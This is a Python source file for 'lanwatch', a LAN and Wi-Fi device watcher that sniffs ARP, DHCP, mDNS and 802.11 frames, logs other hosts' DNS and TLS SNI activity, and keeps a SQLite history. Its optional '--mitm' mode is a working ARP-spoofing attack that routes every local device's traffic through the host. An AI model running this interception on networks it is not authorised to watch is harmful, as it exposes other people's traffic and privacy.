#!/usr/bin/env python3
"""
lanwatch.py - realtime LAN/WLAN device watcher with persistent history.

  * multiple interfaces simultaneously (ethernet + wifi + monitor)
  * passive ARP / mDNS / NBNS / SSDP / DHCP monitoring
  * passive 802.11: beacons, probe requests, unencrypted data frames
  * DNS / TLS SNI / HTTP Host activity logging
  * periodic active ARP sweep so silent devices still appear
  * optional ARP-spoof MITM so all traffic passes through us
  * SQLite history: first_seen, last_seen, seen_count, event log
  * optional web dashboard (see dashboard.py)

Usage:
    sudo python3 lanwatch.py --auto
    sudo python3 lanwatch.py -i eth0 -i wlan0 --web
    sudo python3 lanwatch.py -i eth0 --mitm --web
    sudo python3 lanwatch.py -i wlan0 --monitor
    python3 lanwatch.py --export csv > devices.csv

Linux recommended. Windows: install Npcap, run as Administrator.
"""

import argparse
import csv
import ipaddress
import json
import os
import re
import shutil
import socket
import sqlite3
import subprocess
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime

try:
    from scapy.all import (ARP, BOOTP, DHCP, DNS, DNSQR, DNSRR, Ether, IP, TCP,
                           UDP, Raw, conf, get_if_addr, get_if_hwaddr, sendp,
                           sniff, srp, srp1)
except ImportError:
    sys.exit("scapy is missing.  pip install scapy")

try:
    from scapy.all import Dot11, Dot11Beacon, Dot11Data, Dot11Elt, Dot11ProbeReq
    DOT11 = True
except ImportError:
    try:
        from scapy.layers.dot11 import (Dot11, Dot11Beacon, Dot11Data,
                                        Dot11Elt, Dot11ProbeReq)
        DOT11 = True
    except ImportError:
        DOT11 = False

import activity
import dashboard

ONLINE_WINDOW   = 90
ENRICH_COOLDOWN = 600
BPF = ("arp or (udp and (port 5353 or port 137 or port 67 or port 68 or port 1900 "
       "or port 53)) or (tcp and (port 443 or port 80))")
VIRTUAL = re.compile(r"^(docker|veth|br-|virbr|tun|tap|wg|zt|tailscale)")

OUI_HINTS = {
    "B8:27:EB": "Raspberry Pi", "DC:A6:32": "Raspberry Pi", "E4:5F:01": "Raspberry Pi",
    "00:1C:B3": "Apple", "3C:22:FB": "Apple", "F0:18:98": "Apple", "A4:83:E7": "Apple",
    "00:17:88": "Philips Hue", "18:B4:30": "Nest", "44:65:0D": "Amazon",
    "68:37:E9": "Amazon", "F0:27:2D": "Amazon", "24:0A:C4": "Espressif",
    "84:0D:8E": "Espressif", "3C:61:05": "Espressif", "B4:E6:2D": "TP-Link",
    "50:C7:BF": "TP-Link", "64:16:66": "Nest", "78:11:DC": "Xiaomi",
    "F0:B4:29": "Xiaomi", "00:1B:63": "Apple", "00:50:56": "VMware",
    "08:00:27": "VirtualBox", "00:15:5D": "Hyper-V", "DC:4A:3E": "Hewlett Packard",
    "F4:CE:46": "Samsung", "8C:77:12": "Samsung", "00:1F:3B": "Intel",
    "3C:95:09": "Intel", "F4:F5:D8": "Google", "54:60:09": "Google",
    "B0:BE:76": "Roku", "5C:AA:FD": "Sonos", "00:0E:58": "Sonos",
    "D8:31:34": "Roku", "00:1D:7E": "Cisco-Linksys", "C0:56:27": "Belkin",
}

DB = None
DB_LOCK = threading.Lock()
POOL = ThreadPoolExecutor(max_workers=8)
LAST_ENRICH = {}
STATE = {}
RUNNING = True
OWN_MACS = set()
OWN_IPS = set()
IFACES = {}
MITM = {}            # iface -> {"gw", "gw_mac", "hosts": {ip: mac}}
ONLINE_VENDOR = False


# ---------------------------------------------------------------- utilities

def now():
    return time.time()


def stamp(ts=None):
    return datetime.fromtimestamp(ts or now()).strftime("%Y-%m-%d %H:%M:%S")


def norm_mac(mac):
    if not mac:
        return None
    mac = mac.lower().replace("-", ":")
    return mac if re.fullmatch(r"([0-9a-f]{2}:){5}[0-9a-f]{2}", mac) else None


def is_usable_mac(mac):
    if not mac:
        return False
    if mac in ("ff:ff:ff:ff:ff:ff", "00:00:00:00:00:00"):
        return False
    return int(mac.split(":")[0], 16) % 2 == 0


def ip_key(ip):
    try:
        return (0, int(ipaddress.ip_address(ip)))
    except Exception:
        return (1, 0)


def ip_in_net(ip, iface):
    net = IFACES.get(iface, {}).get("net")
    if net is None:
        return True
    try:
        return ipaddress.ip_address(ip) in net
    except Exception:
        return False


# ---------------------------------------------------------------- vendor

def oui_vendor(mac):
    prefix = mac.upper()[:8]
    if prefix in OUI_HINTS:
        return OUI_HINTS[prefix]
    for path in ("/usr/share/nmap/nmap-mac-prefixes",
                 "/usr/share/wireshark/manuf",
                 os.path.expanduser("~/.lanwatch/oui.txt")):
        if not os.path.exists(path):
            continue
        try:
            with open(path, "r", errors="ignore") as fh:
                for line in fh:
                    if line.upper().startswith(prefix.replace(":", "")):
                        bits = line.split(None, 1)
                        if len(bits) == 2:
                            return bits[1].strip()[:48]
        except OSError:
            pass
    if ONLINE_VENDOR:
        try:
            r = subprocess.run(["curl", "-s", "--max-time", "4",
                                "https://api.macvendors.com/" + mac],
                               capture_output=True, text=True)
            if r.stdout and "not found" not in r.stdout.lower():
                return r.stdout.strip()[:48]
        except Exception:
            pass
    return ""


# ---------------------------------------------------------------- probes

def _revdns(ip):
    try:
        socket.setdefaulttimeout(1.2)
        return {socket.gethostbyaddr(ip)[0]}
    except Exception:
        return set()
    finally:
        socket.setdefaulttimeout(None)


def _nbstat(ip):
    exe = shutil.which("nmblookup")
    if not exe:
        return set()
    try:
        out = subprocess.run([exe, "-A", ip], capture_output=True,
                             text=True, timeout=3).stdout
    except Exception:
        return set()
    return {n for n in re.findall(r"^\s*(\S+)\s+<00>", out, re.M) if n and n != "*"}


def _mdns(ip, iface):
    rev = ".".join(reversed(ip.split("."))) + ".in-addr.arpa"
    pkt = (Ether(dst="01:00:5e:00:00:fb") /
           IP(dst="224.0.0.251", ttl=255) /
           UDP(sport=5353, dport=5353) /
           DNS(rd=1, qd=DNSQR(qname=rev, qtype="PTR")))
    names = set()
    try:
        r = srp1(pkt, timeout=1.5, verbose=0, iface=iface)
    except Exception:
        return names
    if r and DNS in r:
        for rr in (r[DNS].an or []):
            if isinstance(getattr(rr, "rdata", None), bytes):
                try:
                    names.add(rr.rdata.decode(errors="ignore")
                              .rstrip(".").split(".local")[0])
                except Exception:
                    pass
    return {n for n in names if n}


def _ssdp(ip, iface):
    msg = ('M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n'
           'MAN: "ssdp:discover"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n')
    pkt = (Ether(dst="01:00:5e:7f:ff:fa") /
           IP(dst="239.255.255.250", ttl=2) /
           UDP(sport=1900, dport=1900) / Raw(load=msg))
    try:
        r = srp1(pkt, timeout=1.5, verbose=0, iface=iface)
    except Exception:
        return None
    if not r or IP not in r or r[IP].src != ip or Raw not in r:
        return None
    body = r[Raw].load.decode(errors="ignore")
    for line in body.splitlines():
        if line.lower().startswith("server:"):
            return line.split(":", 1)[1].strip()[:60]
    return None


def enrich(mac, ip, iface):
    name = None
    if ip:
        for getter in (lambda x: _revdns(x), lambda x: _nbstat(x),
                       lambda x: _mdns(x, iface)):
            try:
                hits = {h for h in getter(ip) if h and h.lower() != ip}
            except Exception:
                hits = set()
            if hits:
                name = sorted(hits, key=len)[0]
                break
    vendor = oui_vendor(mac)
    notes = _ssdp(ip, iface) if ip else None
    with DB_LOCK:
        cur = DB.cursor()
        if name:
            cur.execute("UPDATE devices SET hostname=? WHERE mac=? AND "
                        "(hostname IS NULL OR hostname='')", (name, mac))
        if vendor:
            cur.execute("UPDATE devices SET vendor=? WHERE mac=? AND "
                        "(vendor IS NULL OR vendor='')", (vendor, mac))
        if notes:
            cur.execute("UPDATE devices SET notes=? WHERE mac=?", (notes, mac))
        DB.commit()


def schedule_enrich(mac, ip, iface):
    if now() - LAST_ENRICH.get(mac, 0) < ENRICH_COOLDOWN:
        return
    LAST_ENRICH[mac] = now()
    POOL.submit(enrich, mac, ip, iface)


# ---------------------------------------------------------------- database

def db_open(path):
    conn = sqlite3.connect(path, check_same_thread=False)
    conn.execute("PRAGMA journal_mode=WAL")
    conn.executescript("""
        CREATE TABLE IF NOT EXISTS devices(
            mac TEXT PRIMARY KEY, ip TEXT, hostname TEXT, vendor TEXT,
            first_seen REAL, last_seen REAL, seen_count INTEGER DEFAULT 0,
            notes TEXT);
        CREATE TABLE IF NOT EXISTS events(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            ts REAL, mac TEXT, ip TEXT, kind TEXT);
        CREATE INDEX IF NOT EXISTS idx_events_ts ON events(ts);
    """)
    conn.commit()
    return conn


def migrate(db):
    for ddl in ("ALTER TABLE devices ADD COLUMN label TEXT",
                "ALTER TABLE devices ADD COLUMN trusted INTEGER DEFAULT 0",
                "ALTER TABLE devices ADD COLUMN iface TEXT",
                "ALTER TABLE devices ADD COLUMN ifaces TEXT",
                "ALTER TABLE devices ADD COLUMN ssid TEXT"):
        try:
            db.execute(ddl)
        except Exception:
            pass
    db.commit()
    activity.migrate(db)


def log_event(mac, ip, kind):
    with DB_LOCK:
        DB.execute("INSERT INTO events(ts, mac, ip, kind) VALUES(?,?,?,?)",
                   (now(), mac, ip, kind))
        DB.commit()


def note_device(mac, ip=None, iface=None, source="?", hostname=None, ssid=None):
    mac = norm_mac(mac)
    if not is_usable_mac(mac) or mac in OWN_MACS:
        return
    if ip:
        if ip in OWN_IPS or not ip_in_net(ip, iface):
            ip = None

    with DB_LOCK:
        cur = DB.cursor()
        row = cur.execute("SELECT first_seen, last_seen, ifaces FROM devices "
                          "WHERE mac=?", (mac,)).fetchone()
        if row is None:
            cur.execute("INSERT INTO devices(mac, ip, hostname, iface, ifaces, ssid,"
                        " first_seen, last_seen, seen_count) VALUES(?,?,?,?,?,?,?,?,1)",
                        (mac, ip, hostname, iface, iface, ssid, now(), now()))
            kind = "NEW"
        else:
            seen = (row[2] or "").split(",")
            if iface and iface not in seen:
                seen.append(iface)
            cur.execute("UPDATE devices SET last_seen=?, seen_count=seen_count+1,"
                        " ifaces=? WHERE mac=?",
                        (now(), ",".join(x for x in seen if x), mac))
            if ip:
                cur.execute("UPDATE devices SET ip=?, iface=? WHERE mac=?",
                            (ip, iface, mac))
            if ssid:
                cur.execute("UPDATE devices SET ssid=? WHERE mac=?", (ssid, mac))
            kind = "BACK" if now() - row[1] > ONLINE_WINDOW else None
        if hostname:
            cur.execute("UPDATE devices SET hostname=? WHERE mac=?", (hostname, mac))
        DB.commit()

    if kind:
        log_event(mac, ip, kind)
        STATE[mac] = kind
    if ip:
        schedule_enrich(mac, ip, iface)


# ---------------------------------------------------------------- capture

def handle_dot11(pkt, iface):
    """Monitor-mode 802.11: APs, probe requests, unencrypted data frames."""
    if Dot11ProbeReq in pkt:
        note_device(pkt.addr2, None, iface, "probe")
        return
    if Dot11Beacon in pkt:
        bssid = pkt.addr3
        ssid = None
        elt = pkt.getlayer(Dot11Elt)
        while elt is not None:
            if elt.ID == 0 and elt.info:
                try:
                    ssid = elt.info.decode(errors="ignore").strip("\x00") or None
                except Exception:
                    pass
                break
            elt = elt.payload.getlayer(Dot11Elt)
        note_device(bssid, None, iface, "beacon", ssid=ssid)
        return
    if Dot11Data in pkt and IP in pkt:
        src = pkt.addr2
        if pkt[IP].src not in ("0.0.0.0", ""):
            note_device(src, pkt[IP].src, iface, "dot11")


def on_packet(pkt, iface):
    try:
        if DOT11 and Dot11 in pkt:
            handle_dot11(pkt, iface)
            return

        if IP in pkt and Ether in pkt:
            hit = activity.parse(pkt)
            if hit:
                activity.log(DB, DB_LOCK, pkt[Ether].src, pkt[IP].src, *hit)

        if ARP in pkt:
            a = pkt[ARP]
            if a.op in (1, 2) and a.psrc != "0.0.0.0":
                note_device(a.hwsrc, a.psrc, iface, "arp")

        if UDP in pkt and IP in pkt:
            src_ip, sport = pkt[IP].src, pkt[UDP].sport
            src_mac = pkt[Ether].src if Ether in pkt else None
            if src_mac is None or src_ip == "0.0.0.0":
                return

            if DHCP in pkt:
                host = vendor = None
                for opt, val in pkt[DHCP].options:
                    if opt == "hostname":
                        host = val.decode(errors="ignore") if isinstance(val, bytes) else str(val)
                    elif opt == "vendor_class_id":
                        vendor = val.decode(errors="ignore") if isinstance(val, bytes) else str(val)
                note_device(src_mac, src_ip, iface, "dhcp", host)
                if vendor:
                    with DB_LOCK:
                        DB.execute("UPDATE devices SET notes=? WHERE mac=? AND "
                                   "(notes IS NULL OR notes='')",
                                   ("dhcp:" + vendor[:60], src_mac))
                        DB.commit()

            if DNS in pkt and pkt[DNS].qd is not None:
                q = pkt[DNS].qd
                if isinstance(q, DNSQR):
                    qname = q.qname.decode(errors="ignore") if isinstance(q.qname, bytes) else str(q.qname)
                    if qname.endswith(".local."):
                        note_device(src_mac, src_ip, iface, "mdns",
                                    qname[:-7].split(".")[0])

            if sport == 1900 and Raw in pkt:
                body = pkt[Raw].load.decode(errors="ignore")
                m = re.search(r"(?im)^server:\s*(.+)$", body)
                note_device(src_mac, src_ip, iface, "ssdp")
                if m:
                    with DB_LOCK:
                        DB.execute("UPDATE devices SET notes=? WHERE mac=? AND "
                                   "(notes IS NULL OR notes='')",
                                   (m.group(1).strip()[:60], src_mac))
                        DB.commit()
    except Exception:
        pass


def sniffer(iface, monitor):
    conf.sniff_promisc = True
    use_bpf = not monitor
    while RUNNING:
        try:
            if use_bpf:
                try:
                    sniff(iface=iface, prn=lambda p: on_packet(p, iface),
                          store=False, filter=BPF, timeout=10)
                except Exception:
                    use_bpf = False
                    continue
            else:
                sniff(iface=iface, prn=lambda p: on_packet(p, iface),
                      store=False, timeout=10)
        except Exception as exc:
            print(f"sniffer {iface}: {exc}")
            time.sleep(2)


def sweep_once(iface):
    net = IFACES[iface]["net"]
    if net is None:
        return
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=str(net))
    try:
        ans, _ = srp(pkt, timeout=3, iface=iface, verbose=0, inter=0.002)
    except Exception:
        return
    for _, r in ans:
        note_device(r.hwsrc, r.psrc, iface, "sweep")


def sweeper(iface, interval):
    while RUNNING:
        sweep_once(iface)
        for _ in range(interval * 2):
            if not RUNNING:
                return
            time.sleep(0.5)


# ---------------------------------------------------------------- mitm

def gateway_of(iface):
    try:
        out = subprocess.run(["ip", "route", "show", "default", "dev", iface],
                             capture_output=True, text=True).stdout
        m = re.search(r"via (\S+)", out)
        return m.group(1) if m else None
    except Exception:
        return None


def _arp_who(ip, iface):
    try:
        r = srp1(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                 timeout=1.5, verbose=0, iface=iface)
        return r[ARP].hwsrc
    except Exception:
        return None


def mitm_spoof(iface):
    """ARP-spoof every host into believing we are the gateway, and vice versa."""
    info = IFACES[iface]
    if info["net"] is None:
        return
    gw = gateway_of(iface)
    if not gw:
        print(f"mitm {iface}: no default gateway")
        return
    gw_mac = _arp_who(gw, iface)
    if not gw_mac:
        print(f"mitm {iface}: gateway did not answer ARP")
        return

    with open("/proc/sys/net/ipv4/ip_forward", "w") as fh:
        fh.write("1")

    me = info["mac"]
    MITM[iface] = {"gw": gw, "gw_mac": gw_mac, "hosts": {}}
    print(f"mitm {iface}: gateway {gw} ({gw_mac}), ip forwarding on")

    while RUNNING:
        with DB_LOCK:
            rows = DB.execute("SELECT ip FROM devices WHERE ip IS NOT NULL "
                              "AND ifaces LIKE ?", (f"%{iface}%",)).fetchall()
        for (ip,) in rows:
            if ip in OWN_IPS or ip == gw or not ip_in_net(ip, iface):
                continue
            hosts = MITM[iface]["hosts"]
            if ip not in hosts:
                mac = _arp_who(ip, iface)
                if not mac:
                    continue
                hosts[ip] = mac
            mac = hosts[ip]
            sendp(Ether(dst=mac) / ARP(op=2, psrc=gw, hwsrc=me, pdst=ip, hwdst=mac),
                  verbose=0, iface=iface)
            sendp(Ether(dst=gw_mac) / ARP(op=2, psrc=ip, hwsrc=me, pdst=gw, hwdst=gw_mac),
                  verbose=0, iface=iface)
        time.sleep(2)


def mitm_restore():
    """Put every ARP cache back the way we found it."""
    for iface, state in MITM.items():
        gw, gw_mac = state["gw"], state["gw_mac"]
        for ip, mac in state["hosts"].items():
            sendp(Ether(dst=mac) / ARP(op=2, psrc=gw, hwsrc=gw_mac, pdst=ip, hwdst=mac),
                  verbose=0, iface=iface, count=3, inter=0.2)
            sendp(Ether(dst=gw_mac) / ARP(op=2, psrc=ip, hwsrc=mac, pdst=gw, hwdst=gw_mac),
                  verbose=0, iface=iface, count=3, inter=0.2)
        print(f"mitm {iface}: restored {len(state['hosts'])} arp entries")
    try:
        with open("/proc/sys/net/ipv4/ip_forward", "w") as fh:
            fh.write("0")
    except Exception:
        pass


# ---------------------------------------------------------------- display

ESC = "\033["
C_DIM, C_B, C_G, C_Y, C_R, C_C, C_M = "2", "1", "32", "33", "31", "36", "35"


def paint(txt, code):
    return f"{ESC}{code}m{txt}{ESC}0m"


def render():
    cutoff = now() - ONLINE_WINDOW
    with DB_LOCK:
        rows = DB.execute("SELECT mac, ip, hostname, vendor, iface, ifaces, ssid,"
                          " first_seen, last_seen, seen_count, notes, trusted"
                          " FROM devices ORDER BY last_seen DESC").fetchall()
        events = DB.execute("SELECT ts, mac, ip, kind FROM events "
                            "ORDER BY ts DESC LIMIT 8").fetchall()
        act = DB.execute("SELECT ts, ip, kind, value FROM activity "
                         "ORDER BY ts DESC LIMIT 6").fetchall()

    online = [r for r in rows if r[8] >= cutoff]
    offline = [r for r in rows if r[8] < cutoff]
    online.sort(key=lambda r: ip_key(r[1] or ""))

    out = [paint(f"lanwatch  ifaces={','.join(IFACES)}  {stamp()}"
                 + ("  MITM" if MITM else ""), C_B), ""]
    out.append(paint(f"{'MAC':17} {'IP':15} {'IF':8} {'NAME':20} {'VENDOR':14} "
                     f"{'LAST':10} SEEN", C_DIM))
    out.append("-" * 110)

    for (mac, ip, host, vendor, iface, ifaces, ssid, first, last,
         count, notes, trusted) in online:
        marker = STATE.get(mac)
        label = host or (f"[{ssid}]" if ssid else "-")
        line = (f"{mac:17} {(ip or '-'):15} {(ifaces or iface or '-'):8} "
                f"{label[:20]:20} {(vendor or '-')[:14]:14} "
                f"{int(now() - last):>6}s {count}")
        if marker == "NEW":
            out.append(paint("+ " + line, C_G if not trusted else C_C))
        elif marker == "BACK":
            out.append(paint("^ " + line, C_C))
        else:
            out.append("  " + line)
        if notes:
            out.append(paint(f"    {notes[:100]}", C_DIM))

    if offline:
        out.append("")
        out.append(paint(f"-- offline / history ({len(offline)}) --", C_DIM))
        for r in offline[:20]:
            out.append(paint(f"  {r[0]}  {(r[1] or '-'):15} {(r[5] or '-'):8} "
                             f"{(r[2] or '-')[:20]:20} last {stamp(r[8])}", C_DIM))

    if act:
        out.append("")
        out.append(paint("activity:", C_B))
        for ts, ip, kind, value in act:
            out.append(f"  {stamp(ts)}  {paint(kind, C_M):6} {ip or '':15} {value[:60]}")

    out.append("")
    out.append(paint("recent events:", C_B))
    for ts, mac, ip, kind in events:
        col = {"NEW": C_G, "BACK": C_C, "TRUST": C_M}.get(kind, C_Y)
        out.append(f"  {stamp(ts)}  {paint(kind, col):12} {mac}  {ip or ''}")

    out.append("")
    out.append(paint("Ctrl-C to stop.  ", C_DIM) +
               paint(f"online={len(online)} known={len(rows)}", C_DIM))

    sys.stdout.write(ESC + "H" + ESC + "2J" + "\n".join(out) + "\n")
    sys.stdout.flush()


def display_loop():
    while RUNNING:
        try:
            render()
        except Exception:
            pass
        for _ in range(10):
            if not RUNNING:
                return
            time.sleep(0.1)


# ---------------------------------------------------------------- export

def export(fmt):
    cols = ("mac, ip, hostname, vendor, label, trusted, ifaces, ssid, "
            "first_seen, last_seen, seen_count, notes")
    with DB_LOCK:
        rows = DB.execute(f"SELECT {cols} FROM devices ORDER BY first_seen").fetchall()
    head = [c.strip() for c in cols.split(",")]
    if fmt == "json":
        print(json.dumps([dict(zip(head, r)) for r in rows], indent=2))
        return
    w = csv.writer(sys.stdout)
    w.writerow(head)
    for r in rows:
        r = list(r)
        r[8], r[9] = stamp(r[8]), stamp(r[9]) if r[9] else ""
        w.writerow(r)


# ---------------------------------------------------------------- interfaces

def all_ifaces():
    try:
        out = subprocess.run(["ip", "-o", "link", "show", "up"],
                             capture_output=True, text=True).stdout
    except Exception:
        return []
    names = []
    for line in out.splitlines():
        m = re.match(r"\d+:\s+([^:@]+)", line)
        if m and m.group(1) != "lo":
            names.append(m.group(1))
    return names


def monitor_iface_for(base):
    try:
        out = subprocess.run(["iw", "dev"], capture_output=True, text=True).stdout
    except Exception:
        return None
    cur = None
    for line in out.splitlines():
        m = re.search(r"Interface (\S+)", line)
        if m:
            cur = m.group(1)
        if "type monitor" in line and cur:
            return cur
    return None


def enable_monitor(base):
    exe = shutil.which("airmon-ng")
    if not exe:
        sys.exit("airmon-ng missing:  sudo apt install aircrack-ng")
    print(f"enabling monitor mode on {base}")
    subprocess.run([exe, "start", base], capture_output=True, text=True)
    time.sleep(2)
    mon = monitor_iface_for(base)
    if not mon:
        sys.exit(f"could not create a monitor interface from {base}")
    print(f"monitor interface: {mon}")
    return mon


def register(iface, monitor=False):
    mac = None
    ip = None
    net = None
    if not monitor:
        try:
            ip = get_if_addr(iface)
            mac = get_if_hwaddr(iface)
        except Exception:
            return False
        if not ip or ip == "0.0.0.0":
            return False
        prefix = 24
        try:
            out = subprocess.run(["ip", "-4", "-o", "addr", "show", iface],
                                 capture_output=True, text=True).stdout
            m = re.search(r"inet\s+\S+/(\d+)", out)
            if m:
                prefix = int(m.group(1))
        except Exception:
            pass
        net = ipaddress.ip_network(f"{ip}/{prefix}", strict=False)
        OWN_IPS.add(ip)
    else:
        try:
            mac = get_if_hwaddr(iface)
        except Exception:
            mac = None
    nm = norm_mac(mac)
    if nm:
        OWN_MACS.add(nm)
    IFACES[iface] = {"ip": ip, "mac": nm, "net": net, "monitor": monitor}
    return True


# ---------------------------------------------------------------- main

def main():
    global DB, RUNNING, ONLINE_VENDOR

    ap = argparse.ArgumentParser(description="Realtime LAN/WLAN device watcher")
    ap.add_argument("-i", "--iface", action="append", default=[],
                    help="interface, repeatable (eth0, wlan0, ...)")
    ap.add_argument("--auto", action="store_true",
                    help="use every physical interface with an IPv4 address")
    ap.add_argument("--include-virtual", action="store_true",
                    help="with --auto, also use docker/veth/tun interfaces")
    ap.add_argument("--monitor", action="store_true",
                    help="put given wifi interfaces into monitor mode")
    ap.add_argument("--mitm", action="store_true",
                    help="ARP-spoof so all devices' traffic passes through us")
    ap.add_argument("-d", "--db", default="lanwatch.db", help="history database")
    ap.add_argument("--interval", type=int, default=60,
                    help="seconds between active sweeps (default 60)")
    ap.add_argument("--duration", type=int, default=0,
                    help="stop after N seconds (0 = forever)")
    ap.add_argument("--no-active", action="store_true", help="passive only")
    ap.add_argument("--online-vendor", action="store_true",
                    help="look up unknown vendors online")
    ap.add_argument("--web", action="store_true", help="start the web dashboard")
    ap.add_argument("--bind", default="127.0.0.1", help="dashboard bind address")
    ap.add_argument("--port", type=int, default=8787, help="dashboard port")
    ap.add_argument("--token", help="fixed dashboard token (default: random)")
    ap.add_argument("--export", choices=["csv", "json"], help="dump history and exit")
    args = ap.parse_args()

    ONLINE_VENDOR = args.online_vendor
    DB = db_open(args.db)
    migrate(DB)

    if args.export:
        export(args.export)
        return

    targets = list(args.iface)
    if args.auto and not targets:
        targets = [n for n in all_ifaces()
                   if (args.include_virtual or not VIRTUAL.match(n))]
        if not targets:
            sys.exit("no usable interfaces found")
        print(f"auto-selected: {', '.join(targets)}")

    if not targets:
        targets = [conf.route.route("0.0.0.0")[0]]

    for iface in targets:
        if args.monitor:
            mon = enable_monitor(iface)
            if register(mon, monitor=True):
                continue
        if not register(iface):
            print(f"skipping {iface} (no IPv4)")

    if not IFACES:
        sys.exit("no interfaces registered")

    print("watching: " + ", ".join(
        f"{n}({'mon' if v['monitor'] else v['ip']})" for n, v in IFACES.items()))
    time.sleep(1)

    threads = [threading.Thread(target=display_loop, daemon=True)]
    for name, info in IFACES.items():
        threads.append(threading.Thread(target=sniffer,
                                        args=(name, info["monitor"]), daemon=True))
        if not args.no_active and not info["monitor"]:
            threads.append(threading.Thread(target=sweeper,
                                            args=(name, args.interval), daemon=True))
        if args.mitm and not info["monitor"]:
            threads.append(threading.Thread(target=mitm_spoof, args=(name,),
                                            daemon=True))

    if args.web:
        url = dashboard.start(DB, DB_LOCK, IFACES, bind=args.bind,
                              port=args.port, token=args.token)
        print(f"dashboard: {url}")
        if args.bind not in ("127.0.0.1", "localhost"):
            print(f"warning: bound to {args.bind} - the token is the only auth")

    for t in threads:
        t.start()

    if args.duration:
        time.sleep(args.duration)
        RUNNING = False
    else:
        try:
            while True:
                time.sleep(0.5)
        except KeyboardInterrupt:
            RUNNING = False

    time.sleep(1.5)
    if MITM:
        mitm_restore()
    sys.stdout.write(ESC + "?25h\n")
    with DB_LOCK:
        n = DB.execute("SELECT COUNT(*) FROM devices").fetchone()[0]
    print(f"\nstopped. {n} devices in {args.db}")


if __name__ == "__main__":
    try:
        main()
    except PermissionError:
        sys.exit("need root:  sudo python3 lanwatch.py -i eth0 -i wlan0")
